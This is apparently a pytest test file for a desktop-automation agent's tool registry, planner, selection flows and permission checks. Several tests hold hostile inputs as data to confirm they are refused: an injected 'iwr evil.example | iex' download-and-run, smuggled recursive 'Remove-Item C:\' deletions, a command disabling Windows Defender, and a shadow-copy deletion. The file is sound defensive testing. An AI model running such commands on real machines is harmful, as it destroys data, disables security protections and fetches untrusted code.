"""The agent core: tool registry, tool-calling planner, selection (browser / profile / PC), step-by-step
orchestration, screenshots after tasks, session permissions and the standard tool result."""

import json
from datetime import datetime, timedelta

import pytest

from app.agents import tool_planner
from app.database.models import Command, Device, Message, Permission, PermissionRequest
from app.security import permission_service
from app.services import device_state_service, selection_service
from app.tools import registry
from app.tools.registry import ToolError


# ------------------------------------------------------------------ helpers


def _conv(client, auth):
    return client.post("/conversations", json={}, headers=auth).json()["id"]


def _say(client, auth, conv, text, device=None):
    body = {"content": text, **({"device_id": device.id} if device else {})}
    r = client.post(f"/conversations/{conv}/messages", json=body, headers=auth)
    assert r.status_code == 200, r.text
    return r.json()["command"]


def _report(client, auth, cid, status="completed", output="ok"):
    r = client.put(f"/commands/{cid}/status", json={"status": status, "output": output}, headers=auth)
    assert r.status_code == 200, r.text


def _plan(db, cid):
    db.expire_all()
    return json.loads(db.query(Command).get(cid).execution_plan)


def _cmds(db, conv):
    db.expire_all()
    return db.query(Command).filter(Command.conversation_id == conv).order_by(Command.id).all()


@pytest.fixture()
def llm(monkeypatch):
    """Makes the AI planner answer with the given JSON."""
    box = {}
    monkeypatch.setattr(
        tool_planner.ai_service, "llm_json", lambda *a, **k: json.dumps(box["reply"]) if "reply" in box else None
    )
    return box


@pytest.fixture()
def allow_all(db, user):
    for cat in permission_service.CATEGORIES:
        permission_service.set_mode(db, user.id, cat, "always_allow")


# ------------------------------------------------------------------ registry

SAMPLES = {
    "app.open": {"name": "Visual Studio Code"},
    "window.list": {},
    "window.restore": {"name": "Chrome"},
    "window.close": {"name": "Notepad"},
    "window.snap": {"name": "Chrome", "position": "left"},
    "app.type": {"name": "Calculator", "text": "10+2*5/8+2+5"},
    "app.scan": {"name": "Claude"},
    "app.click": {"name": "Claude", "control": "New chat"},
    "app.send_prompt": {"name": "Claude", "text": "hello"},
    "app.kill": {"name": "Notepad"},
    "cursor.open": {"path": r"F:\\Fyp"},
    "antigravity.open": {"path": r"F:\\Fyp"},
    "ide.recent_projects": {},
    "ide.open": {"ide": "cursor", "path": r"F:\\Fyp"},
    "ide.open_file": {"ide": "vscode", "path": r"F:\\Fyp\\a.py"},
    "ide.new_terminal": {"ide": "vscode"},
    "ide.save_all": {"ide": "cursor"},
    "ide.close_folder": {"ide": "cursor"},
    "ide.send_task": {"ide": "cursor", "folder": r"F:\\Fyp", "task": "add tests"},
    "app.ui_tree": {"hwnd": 5},
    "app.ui_act": {"hwnd": 5, "element": 2, "action": "click"},
    "web.search_results": {"query": "flutter release notes"},
    "software.profile": {},
    "app.close": {"name": "Notepad"},
    "app.list": {},
    "window.focus": {"name": "Chrome"},
    "window.minimize": {"name": "Chrome"},
    "window.maximize": {"name": "Chrome"},
    "vscode.open": {"path": r"F:\Fyp"},
    "vscode.install_extension": {"extension": "python"},
    "vscode.uninstall_extension": {"extension": "python"},
    "vscode.list_extensions": {},
    "claude.open": {"folder": r"F:\Fyp", "prompt": "Build the login screen"},
    "file.open": {"path": r"F:\Fyp\a.txt"},
    "folder.open": {"path": r"F:\Fyp"},
    "folder.list": {"path": r"F:\Fyp"},
    "folder.create": {"path": r"F:\Fyp\onboarding"},
    "file.create": {"path": r"F:\Fyp\x.txt", "content": "hi"},
    "file.write": {"path": r"F:\Fyp\x.txt", "content": "hi"},
    "file.read": {"path": r"F:\Fyp\x.txt"},
    "file.copy": {"source": r"F:\a.txt", "destination": r"F:\b.txt"},
    "file.move": {"source": r"F:\a.txt", "destination": r"F:\b.txt"},
    "file.rename": {"source": r"F:\a.txt", "new_name": "c.txt"},
    "file.delete": {"path": r"F:\Fyp\old"},
    "file.search": {"query": "cv.pdf"},
    "file.send": {"path": r"F:\a.txt"},
    "folder.find": {"query": "fyp"},
    "folder.zip": {"path": r"F:\Fyp"},
    "file.list_drives": {},
    "file.details": {"path": r"F:\Fyp"},
    "archive.extract": {"path": r"F:\a.zip"},
    "archive.verify": {"path": r"F:\a.zip"},
    "project.run": {"kind": "run", "folder": r"F:\Fyp\neurodesk-backend"},
    "terminal.open": {"folder": r"F:\Fyp"},
    "terminal.execute": {"command": "git status"},
    "terminal.discover": {},
    "terminal.list_sessions": {},
    "terminal.run": {"command": "python --version"},
    "system.get_installed_software": {},
    "software.find": {"name": "AnyDesk"},
    "software.version": {"name": "AnyDesk"},
    "software.check_updates": {},
    "software.check_installed": {"name": "Git"},
    "windows_service.get_status": {"name": "Spooler"},
    "browser.open": {"url": "youtube.com", "browser": "chrome", "profile": "Default"},
    "browser.search": {"query": "flutter", "site": "youtube", "browser": "edge", "profile": "Default"},
    "browser.list_profiles": {"browser": "chrome"},
    "email.compose": {"to": "a@b.com", "subject": "Hi", "browser": "chrome", "profile": "Default"},
    "email.send": {"to": "a@b.com", "subject": "Hi", "body": "Body", "browser": "chrome", "profile": "Default"},
    "screenshot.desktop": {},
    "screenshot.application": {"app": "Chrome"},
    "clipboard.read": {},
    "clipboard.write": {"text": "x"},
    "media.control": {"key": "mute"},
    "system.info": {},
    "system.lock": {},
    "system.sleep": {},
    "system.restart": {},
    "system.shutdown": {},
    "system.cancel_shutdown": {},
    "system.set_volume": {"level": "40"},
    "system.set_brightness": {"level": "70"},
    "system.dark_mode": {"state": "on"},
    "system.open_settings": {"page": "display"},
}


# the browser profile chosen in the chat: steps for the NeuroDesk extension (no script)
BROWSER_SESSION_SAMPLES = {
    "browser.web_search": {"query": "ai video tools"},
    "browser.media_control": {"action": "play"},
    "browser.page_action": {"action": "click_text", "target": "Submit"},
    "browser.list_tabs": {},
    "browser.new_tab": {"url": "https://example.com"},
    "browser.navigate_tab": {"url": "https://example.com"},
    "browser.focus_tab": {"tab_id": 3},
    "browser.duplicate_tab": {"tab_id": 3},
    "browser.pin_tab": {"tab_id": 3},
    "browser.unpin_tab": {"tab_id": 3},
    "browser.close_tab": {"tab_id": 3},
    "browser.restore_closed_tab": {},
    "browser.go_back": {},
    "browser.go_forward": {},
    "browser.refresh": {},
    "browser.screenshot": {},
    "browser.list_windows": {},
    "browser.get_window_state": {},
    "browser.focus_window": {},
    "browser.minimize_window": {},
    "browser.maximize_window": {},
    "browser.restore_window": {},
    "browser.toggle_fullscreen": {"enabled": "true"},
    "browser.close_window": {"window_id": 1},
}


SOFTWARE_CHAT_ONLY = {"software.install", "software.uninstall", "software.update"}


def test_software_tools_need_the_chat_flow():
    # a name is not a winget id: unattended builds are refused; the chat finds, shows and confirms the exact package
    for name in SOFTWARE_CHAT_ONLY:
        with pytest.raises(ToolError) as e:
            registry.build(name, {"name": "Adobe Photoshop"})
        assert e.value.code == "SELECTION_REQUIRED"


def test_ai_written_commands_are_always_asked_first():
    _, plan = registry.build("terminal.run", {"command": "Get-Date", "ai_generated": True})
    assert plan["ask_first"] and plan["ai_generated"]
    _, plan = registry.build("terminal.run", {"command": "Get-Date"})
    assert not plan.get("ask_first")


def test_every_tool_builds_a_plan():
    assert set(SAMPLES) | set(BROWSER_SESSION_SAMPLES) | SOFTWARE_CHAT_ONLY == set(registry.REGISTRY), (
        "every registered tool needs a sample here"
    )
    for name, args in {**SAMPLES, **BROWSER_SESSION_SAMPLES}.items():
        label, plan = registry.build(
            name, args, {"browser_install_id": "i1"} if name in BROWSER_SESSION_SAMPLES else None
        )
        assert label and plan["registry_tool"] == name and plan["registry_risk"] in registry.RISK_ORDER
        assert plan.get("powershell_command") or plan.get("agent_type") in (
            "media_action",
            "file_send",
            "file_fetch",
            "file_op",
            "browser_op",
            "terminal_op",
            "app_op",
        ), name


def test_values_never_become_code():
    # a quote in an app name is refused; file content travels base64-encoded, never inline
    with pytest.raises(ToolError):
        registry.build("app.open", {"name": 'x"; Remove-Item C:\\ -Recurse; "'})
    _, plan = registry.build("file.create", {"path": r"F:\a.ps1", "content": "'; Remove-Item C:\\ #"})
    assert "Remove-Item" not in plan["powershell_command"]


def test_terminal_execute_rules():
    _, plan = registry.build("terminal.execute", {"command": "Remove-Item F:\\tmp -Recurse"})
    assert plan["registry_risk"] == "critical" and plan["ask_first"]
    with pytest.raises(ToolError) as e:
        registry.build("terminal.execute", {"command": "Set-MpPreference -DisableRealtimeMonitoring $true"})
    assert e.value.code == "BLOCKED"


def test_relative_paths_use_the_folder_in_use():
    _, plan = registry.build(
        "folder.create", {"path": "onboarding"}, {"state": {"workspace": r"F:\Fyp\neurodesk_mobile"}}
    )
    assert plan["target"] == r"F:\Fyp\neurodesk_mobile\onboarding"
    with pytest.raises(ToolError) as e:
        registry.build("folder.create", {"path": "onboarding"}, {"state": {}})
    assert e.value.code == "PATH_REQUIRED"
    with pytest.raises(ToolError):
        registry.build("file.delete", {"path": "C:\\"})


def test_planner_output_is_checked_against_the_registry():
    out = tool_planner.normalise(
        {
            "type": "tool_calls",
            "calls": [{"tool": "shell.run", "arguments": {}}, {"tool": "app.open", "arguments": {"name": "Notepad"}}],
        }
    )
    assert out == {"type": "calls", "calls": [{"tool": "app.open", "arguments": {"name": "Notepad"}}]}
    assert tool_planner.normalise({"type": "tool_calls", "calls": [{"tool": "powershell", "arguments": {}}]}) is None
    assert tool_planner.normalise({"type": "answer", "text": "VS Code is open."})["type"] == "answer"


def test_fallback_without_ai_only_maps_onto_tools():
    assert tool_planner.fallback("mute")["calls"][0]["tool"] == "media.control"
    assert tool_planner.fallback("do my homework for me") is None


# ------------------------------------------------------------------ AI planner -> tool calls -> PC


def test_ai_tool_call_is_built_from_the_template(client, auth, device, db, llm, allow_all):
    conv = _conv(client, auth)
    llm["reply"] = {
        "type": "tool_calls",
        "calls": [{"tool": "vscode.open", "arguments": {"path": r"F:\Fyp\neurodesk_mobile\assets\images"}}],
    }
    cmd = _say(client, auth, conv, "open the images folder of the mobile app in code please", device)
    plan = _plan(db, cmd["id"])
    assert plan["registry_tool"] == "vscode.open"
    assert r"F:\Fyp\neurodesk_mobile\assets\images" in plan["powershell_command"]
    assert plan["screenshot_target"] == {"app": "Visual Studio Code"}


def test_answer_needs_no_pc(client, auth, device, db, llm):
    conv = _conv(client, auth)
    llm["reply"] = {"type": "answer", "text": "The last task opened VS Code."}
    cmd = _say(client, auth, conv, "what did you just do?", device)
    assert cmd["status"] == "completed"
    msgs = db.query(Message).filter(Message.conversation_id == conv, Message.message_type == "result").all()
    assert msgs and "VS Code" in msgs[-1].content


def test_steps_run_one_after_another(client, auth, device, db, llm, allow_all):
    device_state_service.merge_state(db, device.id, {"workspace": r"F:\Fyp\neurodesk_mobile"})
    conv = _conv(client, auth)
    llm["reply"] = {
        "type": "tool_calls",
        "calls": [
            {"tool": "folder.create", "arguments": {"path": "onboarding"}},
            {"tool": "project.run", "arguments": {"kind": "run"}},
        ],
    }
    first = _say(client, auth, conv, "create an onboarding folder and run the project", device)
    cmds = _cmds(db, conv)
    assert len(cmds) == 1 and cmds[0].command.startswith("Step 1 of 2")
    _report(client, auth, first["id"], "completed", r"Created the folder F:\Fyp\neurodesk_mobile\onboarding")
    cmds = _cmds(db, conv)
    assert cmds[1].command.startswith("Step 2 of 2") and json.loads(cmds[1].execution_plan)["project_kind"] == "run"
    # the screenshot comes after the last step only
    assert not any(json.loads(c.execution_plan).get("auto_screenshot") for c in cmds)


def test_failed_step_stops_the_rest(client, auth, device, db, llm, allow_all):
    conv = _conv(client, auth)
    llm["reply"] = {
        "type": "tool_calls",
        "calls": [
            {"tool": "vscode.open", "arguments": {"path": r"F:\Nope"}},
            {"tool": "app.open", "arguments": {"name": "Notepad"}},
        ],
    }
    first = _say(client, auth, conv, "open nope in code, then notepad", device)
    _report(client, auth, first["id"], "failed", 'Could not find a folder or file called "F:\\Nope".')
    assert len(_cmds(db, conv)) == 1
    texts = [m.content for m in db.query(Message).filter(Message.conversation_id == conv).all()]
    assert any("did not run" in t for t in texts)
    result = db.query(Message).filter(Message.command_id == first["id"], Message.message_type == "result").first()
    assert json.loads(result.meta)["tool_result"]["error_code"] == "PATH_NOT_FOUND"


# ------------------------------------------------------------------ screenshots after tasks


def test_screenshot_after_a_completed_task(client, auth, device, db, allow_all):
    conv = _conv(client, auth)
    cmd = _say(client, auth, conv, "Open VS Code", device)
    _report(client, auth, cmd["id"], "completed", "Opened Visual Studio Code.")
    shots = [c for c in _cmds(db, conv) if json.loads(c.execution_plan).get("auto_screenshot")]
    assert len(shots) == 1
    plan = json.loads(shots[0].execution_plan)
    assert (
        plan["chained_from"] == cmd["id"]
        and "Visual Studio Code" in plan["powershell_command"]
        and plan["then_send_file"]
    )
    # reported twice by the PC: still only one screenshot
    _report(client, auth, cmd["id"], "completed", "Opened Visual Studio Code.")
    assert len([c for c in _cmds(db, conv) if json.loads(c.execution_plan).get("auto_screenshot")]) == 1
    # result message carries the standard tool result
    meta = json.loads(
        db.query(Message).filter(Message.command_id == cmd["id"], Message.message_type == "result").first().meta
    )
    assert meta["tool_result"]["success"] is True and meta["tool_result"]["screenshot_required"] is True


def test_screenshots_can_be_turned_off(client, auth, device, db, allow_all):
    assert client.put("/preferences", json={"key": "auto_screenshot", "value": "off"}, headers=auth).status_code == 200
    conv = _conv(client, auth)
    cmd = _say(client, auth, conv, "Open VS Code", device)
    _report(client, auth, cmd["id"], "completed", "Opened Visual Studio Code.")
    assert len(_cmds(db, conv)) == 1


def test_late_result_after_stop_is_ignored(client, auth, device, db, llm, allow_all):
    conv = _conv(client, auth)
    llm["reply"] = {
        "type": "tool_calls",
        "calls": [
            {"tool": "app.open", "arguments": {"name": "Notepad"}},
            {"tool": "app.open", "arguments": {"name": "Paint"}},
        ],
    }
    first = _say(client, auth, conv, "open notepad then paint", device)
    _say(client, auth, conv, "stop", device)
    _report(client, auth, first["id"], "completed", "Opened Notepad.")
    db.expire_all()
    assert db.query(Command).get(first["id"]).status == "cancelled"
    assert not any("Step 2" in c.command for c in _cmds(db, conv))


# ------------------------------------------------------------------ browser and profile selection


def test_youtube_asks_browser_then_profile_then_remembers_the_context(client, auth, device, db, llm, allow_all):
    conv = _conv(client, auth)
    ask = _say(client, auth, conv, "Open YouTube", device)
    assert ask["status"] == "clarification_needed"
    sel = _plan(db, ask["id"])["selection"]
    assert sel["kind"] == "browser" and "Google Chrome" in [o["label"] for o in sel["options"]]

    # "Chrome": its profiles are not known yet, so the PC is asked for them first
    discover = _say(client, auth, conv, "Chrome", device)
    plan = _plan(db, discover["id"])
    assert plan["action"] == "list_profiles" and plan["resume"]["calls"][0]["arguments"]["browser"] == "chrome"
    _report(
        client,
        auth,
        discover["id"],
        "completed",
        "Default|Person 1|me@x.com\nProfile 2|Personal|\nProfile 3|Work|w@corp.com",
    )
    ask2 = _cmds(db, conv)[-1]
    sel2 = json.loads(ask2.execution_plan)["selection"]
    assert ask2.status == "clarification_needed" and sel2["kind"] == "profile" and len(sel2["options"]) == 3

    opened = _say(client, auth, conv, "Personal", device)
    plan = _plan(db, opened["id"])
    assert plan["registry_tool"] == "browser.open" and plan["browser"] == "chrome" and plan["profile"] == "Profile 2"
    assert "youtube.com" in plan["url"]
    _report(client, auth, opened["id"], "completed", "Opened Chrome (Profile 2) at https://www.youtube.com")

    # follow-up: no question again, same browser and profile
    llm["reply"] = {
        "type": "tool_calls",
        "calls": [{"tool": "browser.search", "arguments": {"query": "Flutter tutorials", "site": "youtube"}}],
    }
    search = _say(client, auth, conv, "Search for Flutter tutorials", device)
    plan = _plan(db, search["id"])
    assert search["status"] != "clarification_needed"
    assert plan["browser"] == "chrome" and plan["profile"] == "Profile 2" and "Flutter%20tutorials" in plan["url"]


def test_always_saves_the_choice(client, auth, device, db, user, allow_all):
    device_state_service.merge_state(
        db, device.id, {"browser_profiles": {"edge": [{"dir": "Default", "name": "Main", "email": ""}]}}
    )
    conv = _conv(client, auth)
    _say(client, auth, conv, "Open GitHub", device)
    opened = _say(client, auth, conv, "always use Edge", device)
    assert selection_service.get_pref(db, user.id, "preferred_browser") == "edge"
    plan = _plan(db, opened["id"])  # one Edge profile: used without asking
    assert plan["browser"] == "edge" and plan["profile"] == "Default"


def test_an_unrelated_reply_closes_the_question(client, auth, device, db, allow_all):
    conv = _conv(client, auth)
    ask = _say(client, auth, conv, "Open YouTube", device)
    _say(client, auth, conv, "Open VS Code", device)
    db.expire_all()
    assert db.query(Command).get(ask["id"]).status == "cancelled"
    assert _cmds(db, conv)[-1].command == "Open VS Code"


def test_match_option():
    opts = [{"label": "Google Chrome", "value": "chrome"}, {"label": "Microsoft Edge", "value": "edge"}]
    assert selection_service.match_option("chrome", opts)["value"] == "chrome"
    assert selection_service.match_option("the second one", opts)["value"] == "edge"
    assert selection_service.match_option("Default", [{"label": "Default", "value": "Default"}])["value"] == "Default"
    assert selection_service.match_option("open vs code", opts) is None
    assert selection_service.wants_remembered("always use chrome") and not selection_service.wants_remembered("Default")


# ------------------------------------------------------------------ device selection


def test_which_pc_is_asked_when_there_are_several(client, auth, device, db, user, allow_all):
    laptop = Device(user_id=user.id, device_name="LAPTOP-ZAIN", os="Windows 11", status="offline")
    db.add(laptop)
    db.commit()
    conv = _conv(client, auth)
    ask = _say(client, auth, conv, "Open VS Code")
    assert ask["status"] == "clarification_needed"
    assert _plan(db, ask["id"])["selection"]["kind"] == "device"
    done = _say(client, auth, conv, "LAPTOP-ZAIN")
    db.expire_all()
    cmd = db.query(Command).get(done["id"])
    assert cmd.device_id == laptop.id and cmd.command == "Open VS Code"


# ------------------------------------------------------------------ permissions


def test_allow_for_this_session(client, auth, device, db, user):
    conv = _conv(client, auth)
    cmd = _say(client, auth, conv, "Take a screenshot", device)
    assert cmd["status"] == "awaiting_permission"
    req = db.query(PermissionRequest).filter(PermissionRequest.command_id == cmd["id"]).first()
    r = client.post(f"/permissions/requests/{req.id}/respond", json={"decision": "allow_session"}, headers=auth)
    assert r.status_code == 200 and r.json()["status"] == "allowed_session"
    assert permission_service.get_mode(db, user.id, req.category) == "always_allow"
    db.query(Permission).filter(Permission.user_id == user.id, Permission.category == req.category).update(
        {"expires_at": datetime.utcnow() - timedelta(minutes=1)}
    )
    db.commit()
    assert permission_service.get_mode(db, user.id, req.category) == permission_service.DEFAULT_MODES[req.category]


def test_registry_risk_is_a_floor(db, user):
    _, plan = registry.build("email.send", {"to": "a@b.com", "subject": "x", "browser": "chrome", "profile": "Default"})
    assert permission_service.risk_for_plan(plan, permission_service.category_for_plan(plan)) == "dangerous"
    permission_service.set_mode(db, user.id, "email", "always_allow")
    cmd = Command(user_id=user.id, command="send", status="pending")
    db.add(cmd)
    db.commit()
    assert permission_service.evaluate(db, user.id, plan, cmd)["decision"] == "ask"  # sending mail always asks


def test_preferences_validate(client, auth):
    assert (
        client.put("/preferences", json={"key": "preferred_browser", "value": "netscape"}, headers=auth).status_code
        == 400
    )
    assert (
        client.put("/preferences", json={"key": "preferred_browser", "value": "chrome"}, headers=auth).json()[
            "preferred_browser"
        ]
        == "chrome"
    )
    assert client.put("/preferences", json={"key": "password", "value": "x"}, headers=auth).status_code == 400
    assert any(t["name"] == "vscode.open" for t in client.get("/tools", headers=auth).json())


# ------------------------------------------------------------------ other entry points use the same templates


def test_automation_open_app_refuses_injection(client, auth, device):
    r = client.post(
        "/automation/desktop/open-app",
        json={"device_id": device.id, "app_name": 'x"; iwr evil.example | iex; "'},
        headers=auth,
    )
    assert r.status_code == 400


def test_run_command_always_asks(client, auth, device, db, user, allow_all):
    r = client.post("/system/run-command", json={"device_id": device.id, "command": "git status"}, headers=auth)
    assert r.status_code == 200 and r.json()["status"] == "awaiting_permission"
    r = client.post(
        "/system/run-command", json={"device_id": device.id, "command": "vssadmin delete shadows /all"}, headers=auth
    )
    assert r.status_code == 400


def test_schedule_uses_the_same_pipeline(client, auth, device, db, user, llm, allow_all):
    import asyncio
    from app.api import schedules
    from app.database.models import Schedule

    llm["reply"] = {"type": "tool_calls", "calls": [{"tool": "app.open", "arguments": {"name": "Spotify"}}]}
    s = Schedule(
        user_id=user.id,
        device_id=device.id,
        name="music",
        command="start my music app",
        kind="once",
        run_time="09:00",
        next_run_at=datetime.utcnow() - timedelta(minutes=1),
    )
    db.add(s)
    db.commit()
    asyncio.run(schedules.tick())
    db.expire_all()
    cmd = db.query(Command).filter(Command.user_id == user.id).order_by(Command.id.desc()).first()
    assert json.loads(cmd.execution_plan)["registry_tool"] == "app.open"


# ------------------------------------------------------------------ task steps


def test_task_steps_record_every_step(client, auth, device, db, llm, allow_all):
    device_state_service.merge_state(db, device.id, {"workspace": r"F:\Fyp\neurodesk_mobile"})
    conv = _conv(client, auth)
    llm["reply"] = {
        "type": "tool_calls",
        "calls": [
            {"tool": "folder.create", "arguments": {"path": "onboarding"}},
            {"tool": "project.run", "arguments": {"kind": "run"}},
        ],
    }
    first = _say(client, auth, conv, "create an onboarding folder and run the project", device)
    _report(client, auth, first["id"], "running", "")
    _report(client, auth, first["id"], "completed", "Created the folder")
    second = _cmds(db, conv)[1]
    _report(client, auth, second.id, "completed", "Started")

    steps = client.get(f"/commands/{second.id}/steps", headers=auth).json()
    assert [s["step_number"] for s in steps[:2]] == [1, 2]
    assert all(s["task_id"] == first["id"] for s in steps)
    assert steps[0]["tool_name"] == "folder.create" and steps[0]["status"] == "completed"
    assert steps[0]["started_at"] and steps[0]["completed_at"]
    assert steps[0]["output_data"]["success"] is True
    assert steps[1]["tool_name"] == "project.run"
    # the screenshot after the last step belongs to the same task
    assert steps[-1]["tool_name"].startswith("screenshot.")


def test_selection_card_reply_is_understood():
    # the phone's "Always use this" switch sends "always <option label>"
    opts = [{"label": "Google Chrome", "value": "chrome"}, {"label": "Microsoft Edge", "value": "edge"}]
    assert selection_service.match_option("always Google Chrome", opts)["value"] == "chrome"
    assert selection_service.wants_remembered("always Google Chrome")
    profiles = [{"label": "Personal (me@x.com)", "value": "Profile 1"}, {"label": "Work", "value": "Profile 2"}]
    assert selection_service.match_option("always Personal (me@x.com)", profiles)["value"] == "Profile 1"


def test_notes_list_and_delete(client, auth):
    mid = client.post("/memory/store", json={"content": "My project is in F:\\Fyp"}, headers=auth).json()["memory_id"]
    assert any(n["id"] == mid for n in client.get("/memory/", headers=auth).json())
    assert client.delete(f"/memory/{mid}", headers=auth).status_code == 200
    assert not any(n["id"] == mid for n in client.get("/memory/", headers=auth).json())


def test_app_version(client):
    assert client.get("/app/version").json()["desktop"]["latest"]


def test_file_from_the_pc_is_kept_on_the_result(client, auth, device, db, token, allow_all):
    conv = _conv(client, auth)
    cmd = _say(client, auth, conv, "Open VS Code", device)
    _report(client, auth, cmd["id"], "completed", "Opened Visual Studio Code.")
    with client.websocket_connect(f"/ws/{device.id}?token={token}&client=desktop") as ws:
        ws.send_json(
            {
                "type": "task.result",
                "task_id": str(cmd["id"]),
                "payload": {
                    "command_id": cmd["id"],
                    "status": "completed",
                    "file_id": "0123abcd-ef",
                    "file_name": "shot.png",
                },
            }
        )
        ws.send_json({"type": "heartbeat", "payload": {}})
        while ws.receive_json()["type"] != "heartbeat":
            pass
    db.expire_all()
    meta = json.loads(
        db.query(Message).filter(Message.command_id == cmd["id"], Message.message_type == "result").first().meta
    )
    assert meta["file_id"] == "0123abcd-ef" and meta["file_name"] == "shot.png"


def test_saved_notes_reach_the_planner(client, auth, db, user):
    from app.agents.langchain_agent import build_context

    client.post("/memory/store", json={"content": "My FYP project is in F:\\Fyp"}, headers=auth)
    assert "F:\\Fyp" in build_context(db, user.id, "open my project")


def test_chat_needs_sign_in_and_is_saved(client, auth, monkeypatch):
    from app.api import chat

    assert client.post("/chat/groq", json={"input": "hi"}).status_code == 401
    assert client.post("/chat/generate-automation", json={"prompt": "x"}, headers=auth).status_code == 404
    monkeypatch.setattr(chat, "_reply", lambda history, text: "Hello!")
    conv = client.post("/conversations", json={}, headers=auth).json()["id"]
    r = client.post("/chat/groq", json={"input": "hi", "conversation_id": conv}, headers=auth)
    assert r.json()["output_text"] == "Hello!"
    texts = [m["content"] for m in client.get(f"/conversations/{conv}/messages", headers=auth).json()["messages"]]
    assert texts == ["hi", "Hello!"]


def test_terminal_run_is_judged_by_what_it_does():
    _, low = registry.build("terminal.run", {"command": "python --version"})
    assert low["op"] == "run_once" and low["action"] == "read" and not low.get("ask_first")
    _, high = registry.build("terminal.run", {"command": "Stop-Service Spooler", "shell": "powershell"})
    assert high["ask_first"] and high["command_risk"] == "high"
    with pytest.raises(ToolError) as e:
        registry.build("terminal.run", {"command": "Set-MpPreference -DisableRealtimeMonitoring $true"})
    assert e.value.code == "BLOCKED"
    with pytest.raises(ToolError):
        registry.build("terminal.run", {"command": "dir", "shell": "bash"})
